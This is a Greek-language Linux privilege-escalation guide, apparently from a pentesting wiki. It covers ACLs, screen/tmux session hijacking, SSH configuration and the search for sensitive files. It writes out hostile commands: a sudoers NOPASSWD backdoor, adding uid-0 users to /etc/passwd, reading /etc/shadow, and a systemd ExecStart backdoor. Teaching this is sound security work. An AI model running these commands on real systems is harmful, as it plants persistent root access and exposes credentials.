Οι δυνατότητες του Linux παρέχουν σε μια διεργασία **ένα υποσύνολο των διαθέσιμων προνομίων root**. Αυτό ουσιαστικά διασπά τα **προνόμια του root σε μικρότερες και διακριτές μονάδες**. Καθεμία από αυτές τις μονάδες μπορεί στη συνέχεια να εκχωρηθεί ανεξάρτητα σε διεργασίες. Έτσι, το συνολικό σύνολο προνομίων περιορίζεται, μειώνοντας τους κινδύνους εκμετάλλευσης.\
Διαβάστε την ακόλουθη σελίδα για να **μάθετε περισσότερα σχετικά με τις δυνατότητες και τον τρόπο κατάχρησής τους**:


{{#ref}}
../../interesting-files-permissions/linux-capabilities.md
{{#endref}}

## <span class="translation-source-anchor" id="directory-permissions"></span>Δικαιώματα καταλόγων

Σε έναν κατάλογο, το **bit «εκτέλεσης»** σημαίνει ότι ο αντίστοιχος χρήστης μπορεί να κάνει «**cd**» μέσα στον φάκελο.\
Το bit **«ανάγνωσης»** σημαίνει ότι ο χρήστης μπορεί να **παραθέτει** τα **αρχεία**, ενώ το bit **«εγγραφής»** σημαίνει ότι ο χρήστης μπορεί να **διαγράφει** και να **δημιουργεί** νέα **αρχεία**.

## <span class="translation-source-anchor" id="acls"></span>ACL

Οι λίστες ελέγχου πρόσβασης (ACL) αποτελούν ένα δεύτερο επίπεδο διακριτικών δικαιωμάτων, το οποίο μπορεί να **υπερισχύει των παραδοσιακών δικαιωμάτων ugo/rwx**. Αυτά τα δικαιώματα ενισχύουν τον έλεγχο της πρόσβασης σε αρχεία ή καταλόγους, επιτρέποντας ή αρνούμενα δικαιώματα σε συγκεκριμένους χρήστες που δεν είναι ιδιοκτήτες ούτε μέλη της ομάδας. Αυτό το επίπεδο **λεπτομέρειας εξασφαλίζει ακριβέστερη διαχείριση πρόσβασης**. Περισσότερες λεπτομέρειες θα βρείτε [**εδώ**](https://linuxconfig.org/how-to-manage-acls-on-linux).<sup>[[19]](#references)</sup>

**Παραχωρήστε** στον χρήστη «kali» δικαιώματα ανάγνωσης και εγγραφής σε ένα αρχείο:

```bash
setfacl -m u:kali:rw file.txt
#Set it in /etc/sudoers or /etc/sudoers.d/README (if the dir is included)

setfacl -b file.txt #Remove the ACL of the file
```

**Εντοπίστε** αρχεία του συστήματος με συγκεκριμένες ACL:

```bash
getfacl -t -s -R -p /bin /etc /home /opt /root /sbin /usr /tmp 2>/dev/null
```

### <span class="translation-source-anchor" id="hidden-acl-backdoor-on-sudoers-drop-ins"></span>Κρυφή κερκόπορτα ACL στις πρόσθετες ρυθμίσεις sudoers

Μια συνηθισμένη λανθασμένη ρύθμιση είναι ένα αρχείο που ανήκει στον root στο `/etc/sudoers.d/` με λειτουργία `440`, το οποίο εξακολουθεί να παρέχει δικαίωμα εγγραφής σε χρήστη με χαμηλά προνόμια μέσω ACL.

```bash
ls -l /etc/sudoers.d/*
getfacl /etc/sudoers.d/<file>
```

Αν δείτε κάτι σαν `user:alice:rw-`, ο χρήστης μπορεί να προσθέσει έναν κανόνα sudo, παρά τα περιοριστικά bit λειτουργίας:

```bash
echo 'alice ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers.d/<file>
visudo -cf /etc/sudoers.d/<file>
sudo -l
```

Πρόκειται για διαδρομή ACL υψηλού αντίκτυπου για τη διατήρηση πρόσβασης και την κλιμάκωση προνομίων, επειδή είναι εύκολο να παραβλεφθεί σε ελέγχους που βασίζονται μόνο στο `ls -l`.

## <span class="translation-source-anchor" id="open-shell-sessions"></span>Ανοιχτές συνεδρίες κελύφους

Η πρόσβαση μεταξύ χρηστών στο GNU Screen εξαρτάται από τη **ρύθμιση παραμέτρων και την ACL της εκτελούμενης συνεδρίας**, όχι μόνο από την έκδοσή του. Η [τεκμηρίωση του GNU Screen αναφέρει](https://www.gnu.org/software/screen/manual/html_node/Multiuser-Session.html) ότι πρέπει να έχει μεταγλωττιστεί με υποστήριξη πολλών χρηστών· Οι ρυθμίσεις `multiuser on` και μια παραχώρηση `acladd` ή κατάλληλη `aclchg` επιτρέπουν σε άλλον χρήστη να συνδεθεί. [Το εγχειρίδιο απαιτεί επίσης setuid-root](https://www.gnu.org/software/screen/manual/html_node/Invoking-Screen.html) για τον εντοπισμό συνεδρίας μεταξύ χρηστών. Ένα ορατό socket που ανήκει στον root ή ένα δυαδικό αρχείο `screen` με SUID από μόνο του δεν αποδεικνύει ότι υπάρχει δυνατότητα σύνδεσης σε κέλυφος root. Πριν θεωρήσετε ότι πρόκειται για κλιμάκωση προνομίων, επιβεβαιώστε ότι η ενεργή συνεδρία είναι πολλών χρηστών, ότι ο τρέχων χρήστης έχει αποτελεσματικά δικαιώματα εισαγωγής εντολών και ότι το κέλυφος της συνεδρίας εκτελείται ως ο προνομιούχος ιδιοκτήτης.

### <span class="translation-source-anchor" id="screen-sessions-hijacking"></span>Παραβίαση συνεδριών screen

**Λίστα συνεδριών screen**

```bash
screen -ls
screen -ls <username>/ # Show another user' screen sessions

# Socket locations (some systems expose one as symlink of the other)
ls /run/screen/ /var/run/screen/ 2>/dev/null
```

![Παραβίαση συνεδριών screen - Θέσεις socket (ορισμένα συστήματα εκθέτουν το ένα ως συμβολικό σύνδεσμο του άλλου): ls /run/screen/ /var/run/screen/ 2 /dev/null](<../../images/image (141).png>)

**Σύνδεση σε συνεδρία**

```bash
screen -dr <session> #The -d is to detach whoever is attached to it
screen -dr 3350.foo #In the example of the image
screen -x [user]/[session id]
```

## <span class="translation-source-anchor" id="tmux-sessions-hijacking"></span>Παραβίαση συνεδριών tmux

Αυτό ήταν πρόβλημα σε **παλαιότερες εκδόσεις του tmux**. Δεν μπόρεσα να παραβιάσω συνεδρία tmux (v2.1) που είχε δημιουργήσει ο root ως μη προνομιούχος χρήστης.

**Λίστα συνεδριών tmux**

```bash
tmux ls
ps aux | grep tmux #Search for tmux consoles not using default folder for sockets
tmux -S /tmp/dev_sess ls #List using that socket, you can start a tmux session in that socket with: tmux -S /tmp/dev_sess
```

![Θέσεις socket (ορισμένα συστήματα εκθέτουν το ένα ως συμβολικό σύνδεσμο του άλλου) - Παραβίαση συνεδριών tmux: tmux -S /tmp/dev sess ls Λίστα μέσω αυτού του socket· μπορείτε να ξεκινήσετε μια συνεδρία tmux σε αυτό το socket...](<../../images/image (837).png>)

**Σύνδεση σε συνεδρία**

```bash
tmux attach -t myname #If you write something in this session it will appears in the other opened one
tmux attach -d -t myname #First detach the session from the other console and then access it yourself

ls -la /tmp/dev_sess #Check who can access it
rw-rw---- 1 root devs 0 Sep  1 06:27 /tmp/dev_sess #In this case root and devs can
# If you are root or devs you can access it
tmux -S /tmp/dev_sess attach -t 0 #Attach using a non-default tmux socket
```

Δείτε το **μηχάνημα Valentine του HTB** για ένα παράδειγμα.

## SSH

### <span class="translation-source-anchor" id="debian-openssl-predictable-prng---cve-2008-0166"></span>Προβλέψιμη PRNG στο Debian OpenSSL - CVE-2008-0166

Τα κλειδιά που δημιουργήθηκαν με επηρεασμένες εκδόσεις του OpenSSL στο Debian ή σε παράγωγες διανομές κατά την ιστορική περίοδο ευπάθειας ενδέχεται να έχουν προβλέψιμη τυχαιότητα· η τρέχουσα διανομή του συστήματος ή η διορθωμένη έκδοση του OpenSSL δεν αποδεικνύει πώς δημιουργήθηκε ένα παλαιότερο κλειδί. Ελέγξτε το **συγκεκριμένο κλειδί** σε κατάλληλη ιστορική λίστα αποκλεισμού και επαληθεύστε την προέλευσή του. Το εγχειρίδιο του Debian για το [`ssh-vulnkey`](https://manpages.debian.org/wheezy/openssh-client/ssh-vulnkey.1.en.html) περιγράφει τον έλεγχο δημόσιων κλειδιών και του `authorized_keys`, ενώ το [DSA-1571-1](https://security-tracker.debian.org/tracker/DSA-1571-1) καταγράφει τη διόρθωση του OpenSSL. Μια καταχώριση στο `authorized_keys` ενός προνομιούχου λογαριασμού αποτελεί ένδειξη για πιθανή κλιμάκωση δικαιωμάτων μόνο αν μπορεί να ανακτηθεί το αντίστοιχο ιδιωτικό κλειδί και η ισχύουσα πολιτική SSH εξακολουθεί να αποδέχεται αυτό το κλειδί για τον συγκεκριμένο λογαριασμό· ένα αδύναμο κλειδί **κεντρικού υπολογιστή** δεν αποτελεί από μόνο του διαπιστευτήριο σύνδεσης. Αντικαταστήστε τα παραβιασμένα κλειδιά και καταργήστε τις παλιές εξουσιοδοτήσεις τους.

### <span class="translation-source-anchor" id="ssh-interesting-configuration-values"></span>Ενδιαφέρουσες τιμές διαμόρφωσης SSH

- **PasswordAuthentication:** Καθορίζει αν επιτρέπεται ο έλεγχος ταυτότητας με κωδικό πρόσβασης. Η προεπιλογή του upstream OpenSSH είναι `yes`· η διαμόρφωση της διανομής μπορεί να την παρακάμψει.
- **PubkeyAuthentication:** Καθορίζει αν επιτρέπεται ο έλεγχος ταυτότητας με δημόσιο κλειδί. Η προεπιλογή είναι `yes`.
- **PermitEmptyPasswords**: Όταν επιτρέπεται ο έλεγχος ταυτότητας με κωδικό πρόσβασης, καθορίζει αν ο διακομιστής επιτρέπει τη σύνδεση σε λογαριασμούς με κενό κωδικό πρόσβασης. Η προεπιλογή είναι `no`.

### <span class="translation-source-anchor" id="login-control-files"></span>Αρχεία ελέγχου σύνδεσης

Αυτά τα αρχεία επηρεάζουν το ποιος μπορεί να συνδεθεί και με ποιον τρόπο:

- **`/etc/nologin`**: αν υπάρχει, αποκλείει τις συνδέσεις μη-root χρηστών και εμφανίζει το μήνυμά του.
- **`/etc/securetty`**: περιορίζει τα σημεία από τα οποία μπορεί να συνδεθεί ο root (λίστα επιτρεπόμενων TTY).
- **`/etc/motd`**: μήνυμα μετά τη σύνδεση (ενδέχεται να αποκαλύπτει λεπτομέρειες για το περιβάλλον ή τη συντήρηση).

### <span class="translation-source-anchor" id="permitrootlogin"></span>Επιτρέψτε τη σύνδεση root

Καθορίζει αν ο root μπορεί να συνδεθεί μέσω ssh. Η προεπιλογή του OpenSSH upstream είναι `prohibit-password`· οι ρυθμίσεις της διανομής μπορούν να την παρακάμψουν. Πιθανές τιμές:

- `yes`: ο root μπορεί να συνδεθεί με κωδικό πρόσβασης και ιδιωτικό κλειδί
- `without-password` ή `prohibit-password`: ο root μπορεί να συνδεθεί μόνο με ιδιωτικό κλειδί
- `forced-commands-only`: ο root μπορεί να συνδεθεί μόνο με ιδιωτικό κλειδί και εφόσον έχουν καθοριστεί οι επιλογές εντολών
- `no` : no

### <span class="translation-source-anchor" id="trusted-ssh-user-certificate-authorities"></span>Αξιόπιστες αρχές έκδοσης πιστοποιητικών χρηστών SSH

Το `TrustedUserCAKeys` ορίζει τα δημόσια κλειδιά που εμπιστεύεται το sshd για την υπογραφή πιστοποιητικών **χρηστών** . Αν το αντίστοιχο ιδιωτικό κλειδί CA είναι αναγνώσιμο από χρήστη με χαμηλότερα δικαιώματα, εξετάστε ποιος μπορεί να αποκτήσει πιστοποιητικό και με ποια κύρια ονόματα λογαριασμού θα μπορούσε να πιστοποιηθεί. Τα `AuthorizedPrincipalsFile` ή `AuthorizedPrincipalsCommand` μπορούν να περιορίσουν τα αποδεκτά ονόματα· αν δεν έχει ρυθμιστεί κανένα από τα δύο, το πιστοποιητικό πρέπει να περιέχει το όνομα του λογαριασμού-στόχου. Το `PermitRootLogin prohibit-password` αποκλείει τον έλεγχο ταυτότητας του root με κωδικό πρόσβασης, αλλά μπορεί να επιτρέπει τον έλεγχο ταυτότητας με πιστοποιητικό. Η έκθεση μιας διαδρομής κλειδιού από μόνη της δεν αποδεικνύει πρόσβαση: επιβεβαιώστε το ζεύγος δημόσιου/ιδιωτικού κλειδιού, τους ενεργούς κανόνες `Match`, την πολιτική λογαριασμού, τη φράση πρόσβασης του κλειδιού, την ανάκληση και τους αποδεκτούς αλγόριθμους υπογραφής. Μην συμπεριλαμβάνετε δεδομένα ιδιωτικών κλειδιών στα αποτελέσματα απαρίθμησης. Δείτε το [εγχειρίδιο ρυθμίσεων διακομιστή OpenSSH](https://man.openbsd.org/sshd_config#TrustedUserCAKeys).

Ένα ιδιωτικό κλειδί CA μπορεί επίσης να χρησιμοποιηθεί **χωρίς να είναι αναγνώσιμο** από τον τρέχοντα χρήστη, αν ένας κανόνας εκχώρησης προνομίων επιτρέπει στον χρήστη να εκτελέσει χωρίς περιορισμούς ένα [εργαλείο υπογραφής πιστοποιητικών όπως το `ssh-keygen -s`](https://man.openbsd.org/ssh-keygen#-s) με την ταυτότητα του κατόχου του κλειδιού. Συσχετίστε την ακριβή επιτρεπόμενη εντολή και τα ορίσματά της με την πρόσβαση του λογαριασμού υπογραφής στο κλειδί, τη δημόσια CA που εμπιστεύεται η ενεργή διαμόρφωση του sshd, το κύριο όνομα που γίνεται αποδεκτό για τον λογαριασμό-στόχο, την ισχύ του πιστοποιητικού και την πολιτική σύνδεσης του συγκεκριμένου λογαριασμού. Μια εντολή υπογραφής που έχει εκχωρηθεί ή ένα αρχείο αξιόπιστης CA από μόνο του δεν αποδεικνύει πρόσβαση σε άλλον λογαριασμό· μην υπογράφετε δοκιμαστικό πιστοποιητικό κατά την παθητική απαρίθμηση.

Για τη χωριστή διαδρομή εμπιστοσύνης CA ανά λογαριασμό, δείτε την [σύγχυση οριοθέτησης κύριου ονόματος σε πιστοποιητικό SSH](../../../network-services-pentesting/pentesting-ssh.md#ssh-certificate-principal-delimiter-confusion).

### <span class="translation-source-anchor" id="authorizedkeysfile"></span>Αρχείο εξουσιοδοτημένων κλειδιών

Καθορίζει τα αρχεία που περιέχουν τα δημόσια κλειδιά τα οποία μπορούν να χρησιμοποιηθούν για τον έλεγχο ταυτότητας χρηστών. Μπορεί να περιέχει δείκτες όπως το `%h`, ο οποίος αντικαθίσταται από τον αρχικό κατάλογο. **Μπορείτε να ορίσετε απόλυτες διαδρομές** (που αρχίζουν με `/`) ή **σχετικές διαδρομές από τον αρχικό κατάλογο του χρήστη**. Για παράδειγμα:

```bash
AuthorizedKeysFile    .ssh/authorized_keys access
```

Με αυτήν τη ρύθμιση, αν προσπαθήσετε να συνδεθείτε με το **ιδιωτικό** κλειδί του χρήστη «**testusername**», το ssh θα συγκρίνει το δημόσιο κλειδί του κλειδιού σας με εκείνα που βρίσκονται στα `/home/testusername/.ssh/authorized_keys` και `/home/testusername/access`

### ForwardAgent/AllowAgentForwarding

Η προώθηση του SSH agent σάς επιτρέπει να **χρησιμοποιείτε τα τοπικά σας κλειδιά SSH αντί να αφήνετε κλειδιά** (χωρίς φράσεις πρόσβασης!) στον διακομιστή σας. Έτσι, θα μπορείτε να **μεταπηδάτε** μέσω ssh **σε έναν κεντρικό υπολογιστή** και από εκεί να **μεταπηδάτε σε έναν άλλο** **χρησιμοποιώντας** το **κλειδί** που βρίσκεται στον **αρχικό σας κεντρικό υπολογιστή**.

Πρέπει να ορίσετε αυτήν την επιλογή στο `$HOME/.ssh.config` ως εξής:

```
Host example.com
  ForwardAgent yes
```

Σημειώστε ότι, αν το `Host` είναι `*` κάθε φορά που ο χρήστης μεταβαίνει σε διαφορετικό μηχάνημα, αυτός ο κεντρικός υπολογιστής θα μπορεί να έχει πρόσβαση στα κλειδιά (κάτι που αποτελεί ζήτημα ασφάλειας).

Το αρχείο `/etc/ssh_config` μπορεί να **παρακάμψει** αυτήν την **επιλογή** και να επιτρέψει ή να απαγορεύσει αυτήν τη ρύθμιση.\
Το αρχείο `/etc/sshd_config` μπορεί να **επιτρέψει** ή να **απαγορεύσει** την προώθηση του ssh-agent με τη λέξη-κλειδί `AllowAgentForwarding` (η προεπιλογή είναι να επιτρέπεται).

Αν διαπιστώσετε ότι η προώθηση πράκτορα είναι ρυθμισμένη σε ένα περιβάλλον, διαβάστε την ακόλουθη σελίδα, καθώς **ενδέχεται να μπορείτε να την εκμεταλλευτείτε για να κλιμακώσετε τα προνόμιά σας**:


{{#ref}}
../../user-information/ssh-forward-agent-exploitation.md
{{#endref}}

## <span class="translation-source-anchor" id="interesting-files"></span>Ενδιαφέροντα αρχεία

### <span class="translation-source-anchor" id="profiles-files"></span>Αρχεία προφίλ

Το αρχείο `/etc/profile` και τα αρχεία στον κατάλογο `/etc/profile.d/` είναι **σενάρια που εκτελούνται όταν ένας χρήστης ανοίγει νέο κέλυφος**. Επομένως, αν μπορείτε να **γράψετε ή να τροποποιήσετε οποιοδήποτε από αυτά, μπορείτε να κλιμακώσετε τα προνόμιά σας**.

```bash
ls -l /etc/profile /etc/profile.d/
```

Αν εντοπίσετε κάποιο ασυνήθιστο σενάριο προφίλ, θα πρέπει να το ελέγξετε για **ευαίσθητες πληροφορίες**.

### <span class="translation-source-anchor" id="passwdshadow-files"></span>Αρχεία passwd/shadow

Ανάλογα με το λειτουργικό σύστημα, τα αρχεία `/etc/passwd` και `/etc/shadow` μπορεί να έχουν διαφορετική ονομασία ή να υπάρχει αντίγραφο ασφαλείας. Επομένως, συνιστάται να **τα εντοπίσετε όλα** και να **ελέγξετε αν μπορείτε να τα διαβάσετε** , ώστε να δείτε **αν περιέχουν κατακερματισμούς** :

```bash
#Passwd equivalent files
cat /etc/passwd /etc/pwd.db /etc/master.passwd /etc/group 2>/dev/null
#Shadow equivalent files
cat /etc/shadow /etc/shadow- /etc/shadow~ /etc/gshadow /etc/gshadow- /etc/master.passwd /etc/spwd.db /etc/security/opasswd 2>/dev/null
```

Σε ορισμένες περιπτώσεις, μπορείτε να βρείτε **κατακερματισμούς κωδικών πρόσβασης** μέσα στο αρχείο `/etc/passwd` (ή σε κάποιο ισοδύναμό του).

```bash
grep -v '^[^:]*:[x\*]' /etc/passwd /etc/pwd.db /etc/master.passwd /etc/group 2>/dev/null
```

### <span class="translation-source-anchor" id="writable-etcpasswd"></span>Εγγράψιμο /etc/passwd

Αρχικά, δημιουργήστε έναν κωδικό πρόσβασης με μία από τις ακόλουθες εντολές.

```
openssl passwd -1 -salt hacker hacker
mkpasswd -m SHA-512 hacker
python2 -c 'import crypt; print crypt.crypt("hacker", "$6$salt")'
```

Στη συνέχεια, προσθέστε τον χρήστη `hacker` και τον κωδικό πρόσβασης που δημιουργήθηκε.

```
hacker:GENERATED_PASSWORD_HERE:0:0:Hacker:/root:/bin/bash
```

Π.χ.: `hacker:$1$hacker$TzyKlv0/R/c28R.GAeLw.1:0:0:Hacker:/root:/bin/bash`

Τώρα μπορείτε να χρησιμοποιήσετε την εντολή `su` με τα στοιχεία `hacker:hacker`

Εναλλακτικά, μπορείτε να χρησιμοποιήσετε τις ακόλουθες γραμμές για να προσθέσετε έναν εικονικό χρήστη χωρίς κωδικό πρόσβασης.\
ΠΡΟΕΙΔΟΠΟΙΗΣΗ: ενδέχεται να μειώσετε το τρέχον επίπεδο ασφάλειας του μηχανήματος.

```
echo 'dummy::0:0::/root:/bin/bash' >>/etc/passwd
su - dummy
```

ΣΗΜΕΙΩΣΗ: Στις πλατφόρμες BSD, το `/etc/passwd` βρίσκεται στα `/etc/pwd.db` και `/etc/master.passwd`, ενώ το `/etc/shadow` έχει μετονομαστεί σε `/etc/spwd.db`.

Θα πρέπει να ελέγξετε αν μπορείτε να **γράψετε σε ορισμένα ευαίσθητα αρχεία**. Για παράδειγμα, μπορείτε να γράψετε σε κάποιο **αρχείο ρυθμίσεων υπηρεσίας**;

```bash
find / '(' -type f -or -type d ')' '(' '(' -user $USER ')' -or '(' -perm -o=w ')' ')' 2>/dev/null | grep -v '/proc/' | grep -v $HOME | sort | uniq #Find files owned by the user or writable by anybody
for g in `groups`; do find \( -type f -or -type d \) -group $g -perm -g=w 2>/dev/null | grep -v '/proc/' | grep -v $HOME; done #Find files writable by any group of the user
```

Για παράδειγμα, αν το μηχάνημα εκτελεί διακομιστή **tomcat** και μπορείτε να **τροποποιήσετε το αρχείο ρυθμίσεων της υπηρεσίας Tomcat στον κατάλογο /etc/systemd/,** τότε μπορείτε να αλλάξετε τις γραμμές:

```
ExecStart=/path/to/backdoor
User=root
Group=root
```

Η κερκόπορτά σας θα εκτελεστεί την επόμενη φορά που θα ξεκινήσει το tomcat.

### <span class="translation-source-anchor" id="check-folders"></span>Έλεγχος καταλόγων

Οι ακόλουθοι κατάλογοι ενδέχεται να περιέχουν αντίγραφα ασφαλείας ή ενδιαφέρουσες πληροφορίες: **/tmp**, **/var/tmp**, **/var/backups, /var/mail, /var/spool/mail, /etc/exports, /root** (Πιθανότατα δεν θα μπορείτε να διαβάσετε τον τελευταίο, αλλά δοκιμάστε).

```bash
ls -a /tmp /var/tmp /var/backups /var/mail/ /var/spool/mail/ /root
```

### <span class="translation-source-anchor" id="weird-locationowned-files"></span>Ασυνήθιστες τοποθεσίες/αρχεία με ιδιοκτησία

```bash
#root owned files in /home folders
find /home -user root 2>/dev/null
#Files owned by other users in folders owned by me
for d in `find /var /etc /home /root /tmp /usr /opt /boot /sys -type d -user $(whoami) 2>/dev/null`; do find $d ! -user `whoami` -exec ls -l {} \; 2>/dev/null; done
#Files owned by root, readable by me but not world readable
find / -type f -user root ! -perm -o=r 2>/dev/null
#Files owned by me or world writable
find / '(' -type f -or -type d ')' '(' '(' -user $USER ')' -or '(' -perm -o=w ')' ')' ! -path "/proc/*" ! -path "/sys/*" ! -path "$HOME/*" 2>/dev/null
#Writable files by each group I belong to
for g in `groups`;
      do printf "  Group $g:\n";
      find / '(' -type f -or -type d ')' -group $g -perm -g=w ! -path "/proc/*" ! -path "/sys/*" ! -path "$HOME/*" 2>/dev/null
      done
done
```

### <span class="translation-source-anchor" id="modified-files-in-last-mins"></span>Τροποποιημένα αρχεία τα τελευταία λεπτά

```bash
find / -type f -mmin -5 ! -path "/proc/*" ! -path "/sys/*" ! -path "/run/*" ! -path "/dev/*" ! -path "/var/lib/*" 2>/dev/null
```

### <span class="translation-source-anchor" id="sqlite-db-files"></span>Αρχεία βάσης δεδομένων Sqlite

```bash
find / -name '*.db' -o -name '*.sqlite' -o -name '*.sqlite3' 2>/dev/null
```

Για αναγνώσιμες βάσεις δεδομένων εφαρμογών, εξετάστε τα ονόματα των πινάκων και των στηλών για ονόματα χρηστών και κατακερματισμούς κωδικών πρόσβασης. Ο εντοπισμός ενός κατακερματισμού, η ανάκτηση του αντίστοιχου κωδικού πρόσβασης και η απόδειξη ότι χρησιμοποιείται ξανά για έναν τοπικό λογαριασμό είναι ξεχωριστά βήματα· μια γενική συμβολοσειρά 32 δεκαεξαδικών χαρακτήρων δεν αρκεί για να συναχθεί ότι πρόκειται για MD5 ή ότι παρέχει πρόσβαση σε λογαριασμό.

### <span class="translation-source-anchor" id="_history-sudo_as_admin_successful-profile-bashrc-httpdconf-plan-htpasswd-git-credentials-rhosts-hostsequiv-dockerfile-docker-composeyml-files"></span>\*\_αρχεία history, .sudo_as_admin_successful, profile, bashrc, httpd.conf, .plan, .htpasswd, .git-credentials, .rhosts, hosts.equiv, Dockerfile, docker-compose.yml

```bash
find / -type f \( -name "*_history" -o -name ".sudo_as_admin_successful" -o -name ".profile" -o -name "*bashrc" -o -name "httpd.conf" -o -name "*.plan" -o -name ".htpasswd" -o -name ".git-credentials" -o -name "*.rhosts" -o -name "hosts.equiv" -o -name "Dockerfile" -o -name "docker-compose.yml" \) 2>/dev/null
```

Αν ένα αναγνώσιμο ιστορικό κελύφους περιέχει μια εντολή `sudo` ακολουθούμενη από μια σύντομη γραμμή που μοιάζει με κωδικό πρόσβασης, εξετάστε χειροκίνητα τις γύρω γραμμές. Ένας κωδικός πρόσβασης που πληκτρολογείται στη συνηθισμένη προτροπή του `sudo` δεν αποθηκεύεται στο ιστορικό του κελύφους· μια επόμενη γραμμή είναι απλώς πιθανή κατά λάθος είσοδος στο κέλυφος, όχι απόδειξη έγκυρου κωδικού πρόσβασης. Ο δείκτης `.sudo_as_admin_successful` καταγράφει προηγούμενη χρήση, όχι τρέχουσα εξουσιοδότηση.

### <span class="translation-source-anchor" id="hidden-files"></span>Κρυφά αρχεία

```bash
find / -type f -iname ".*" -ls 2>/dev/null
```

### <span class="translation-source-anchor" id="scriptbinaries-in-path"></span>**Σενάρια/δυαδικά αρχεία στο PATH**

```bash
for d in `echo $PATH | tr ":" "\n"`; do find $d -name "*.sh" 2>/dev/null; done
for d in `echo $PATH | tr ":" "\n"`; do find $d -type f -executable 2>/dev/null; done
```

### <span class="translation-source-anchor" id="web-files"></span>**Αρχεία ιστού**

```bash
ls -alhR /var/www/ 2>/dev/null
ls -alhR /srv/www/htdocs/ 2>/dev/null
ls -alhR /usr/local/www/apache22/data/
ls -alhR /opt/lampp/htdocs/ 2>/dev/null
```

### <span class="translation-source-anchor" id="backups"></span>**Αντίγραφα ασφαλείας**

Εξετάστε τα αναγνώσιμα αρχεία μέσα στους καταλόγους αντιγράφων ασφαλείας, καθώς και αρχεία των οποίων τα **ονόματα** περιέχουν τη λέξη `backup`: ακόμη και ένα αρχείο με ασαφές όνομα ή κρυπτογραφημένη κατάληξη μπορεί να αποκαλύψει παλιά δεδομένα εφαρμογής. Ένα κρυπτογραφημένο αρχείο είναι απλώς υποψήφια πηγή έκθεσης. Η ανάκτηση του κωδικού πρόσβασης, η εξέταση των περιεχομένων του, η ανάκτηση ενός κατακερματισμού εφαρμογής και η επαναχρησιμοποίηση αυτού του κωδικού πρόσβασης για λογαριασμό Unix είναι ξεχωριστά βήματα που πρέπει να επαληθευτούν· ένας κατακερματισμός σε ένα αρχείο δεν αποδεικνύει ότι είναι δυνατή η τοπική σύνδεση.

Τα αναγνώσιμα αντίγραφα ασφαλείας εικονικών μηχανών αξίζουν εξίσου προσεκτικό έλεγχο. Ένα αρχείο ρυθμίσεων VirtualBox `.vbox` μπορεί να προσδιορίζει συνδεδεμένες εικόνες `.vdi` και να περιέχει μεταδεδομένα κρυπτογραφημένου κλειδιού δίσκου· [Η τεκμηρίωση του VirtualBox αναφέρει ότι το κρυπτογραφημένο κλειδί δεδομένων αποθηκεύεται στις ρυθμίσεις της εικονικής μηχανής](https://docs.oracle.com/en/virtualization/virtualbox/7.0/user/AdvancedTopics.html). Για να είναι δυνατός ο έλεγχος του δίσκου εκτός σύνδεσης, πρέπει να είναι προσβάσιμα τόσο το αρχείο ρυθμίσεων όσο και η εικόνα. Ένας τόμος επισκέπτη μπορεί να έχει το δικό του [επίπεδο κρυπτογράφησης LUKS](https://gitlab.com/cryptsetup/cryptsetup/-/blob/main/man/cryptsetup.8.adoc), για το οποίο απαιτείται ξεχωριστό κλειδί. Ακόμη και μετά από εξουσιοδοτημένη αποκρυπτογράφηση, παλιά σενάρια ή αρχεία ρυθμίσεων ενδέχεται να περιέχουν κωδικό πρόσβασης· βεβαιωθείτε ότι τα διαπιστευτήρια ισχύουν για λογαριασμό του συστήματος και ότι η ισχύουσα πολιτική `sudo` επιτρέπει την εκτέλεση προνομιακής εντολής, προτού το χαρακτηρίσετε τοπική κλιμάκωση προνομίων. Καταγράψτε τις διαδρομές και τα δικαιώματα χωρίς να αντιγράψετε, να αποκρυπτογραφήσετε ή να προσαρτήσετε εικόνες κατά την παθητική απαρίθμηση.

Κατά την εξέταση ενός αναγνώσιμου αρχείου, εμφανίστε πρώτα τα ονόματα των μελών του πριν από οποιαδήποτε εξαγωγή: ενδέχεται να υπάρχουν κρυφά αρχεία αυθεντικοποίησης, υλικό με κωδικούς ανάκτησης ή κλειδιά SSH, ακόμη κι αν τα ενεργά αντίγραφά τους είναι προστατευμένα. Τα ονόματα αρχείων αποτελούν μόνο ένα στοιχείο προς διερεύνηση· επαληθεύστε ξεχωριστά το υλικό και τυχόν επαναχρησιμοποίηση λογαριασμού.

Δώστε προτεραιότητα σε **αναγνώσιμα αρχεία που ανήκουν σε άλλον χρήστη** στους καταλόγους αντιγράφων ασφαλείας, ιδίως σε αρχεία που ανήκουν στον root και σε όσα είναι προσβάσιμα μέσω συμμετοχής σε ομάδα. Ένα παλιό αρχείο μπορεί να περιέχει ρυθμίσεις ή μυστικό αυθεντικοποίησης, ακόμη κι αν το ενεργό αντίγραφο είναι προστατευμένο. Για ένα τοπικό περιβάλλον χρήστη αντιγράφων ασφαλείας, όπως το [Backrest](https://garethgeorge.github.io/backrest/), ελέγξτε τον ενεργό λογαριασμό της υπηρεσίας και αν ένας χρήστης με λιγότερα προνόμια μπορεί να διαβάσει τις ρυθμίσεις της ή να συνδεθεί στο περιβάλλον χρήστη. Τα [άγκιστρά](https://garethgeorge.github.io/backrest/docs/hooks) του και η [διεπαφή εντολών restic](https://github.com/garethgeorge/backrest/blob/main/proto/v1/service.proto) μπορούν να λειτουργούν με τα δικαιώματα πρόσβασης σε αρχεία και εκτέλεσης εντολών του δαίμονα· ένας ακροατής που δέχεται συνδέσεις μόνο μέσω loopback δεν αρκεί από μόνος του για να καθοριστεί ο αντίκτυπος. Το `passwordBcrypt` του Backrest είναι ένα hash bcrypt κωδικοποιημένο σε base64 στον [κώδικα ελέγχου ταυτότητάς](https://github.com/garethgeorge/backrest/blob/main/internal/auth/auth.go) του, όχι ένας κωδικός πρόσβασης απλού κειμένου. Επιβεβαιώστε την ταυτότητα της υπηρεσίας, την εγκυρότητα των διαπιστευτηρίων και την πρόσβαση στο σχετικό πλάνο ή αποθετήριο προτού θεωρήσετε ένα εκτεθειμένο αρχείο αρχειοθέτησης ή περιβάλλον χρήστη ως όριο προνομίων.

```bash
find /var /etc /bin /sbin /home /usr/local/bin /usr/local/sbin /usr/bin /usr/games /usr/sbin /root /tmp -type f \( -name "*backup*" -o -name "*\.bak" -o -name "*\.bck" -o -name "*\.bk" \) 2>/dev/null
```

### <span class="translation-source-anchor" id="known-files-containing-passwords"></span>Γνωστά αρχεία που περιέχουν κωδικούς πρόσβασης

Διαβάστε τον κώδικα του [**linPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/linPEAS), αναζητά **αρκετά πιθανά αρχεία που ενδέχεται να περιέχουν κωδικούς πρόσβασης**.\
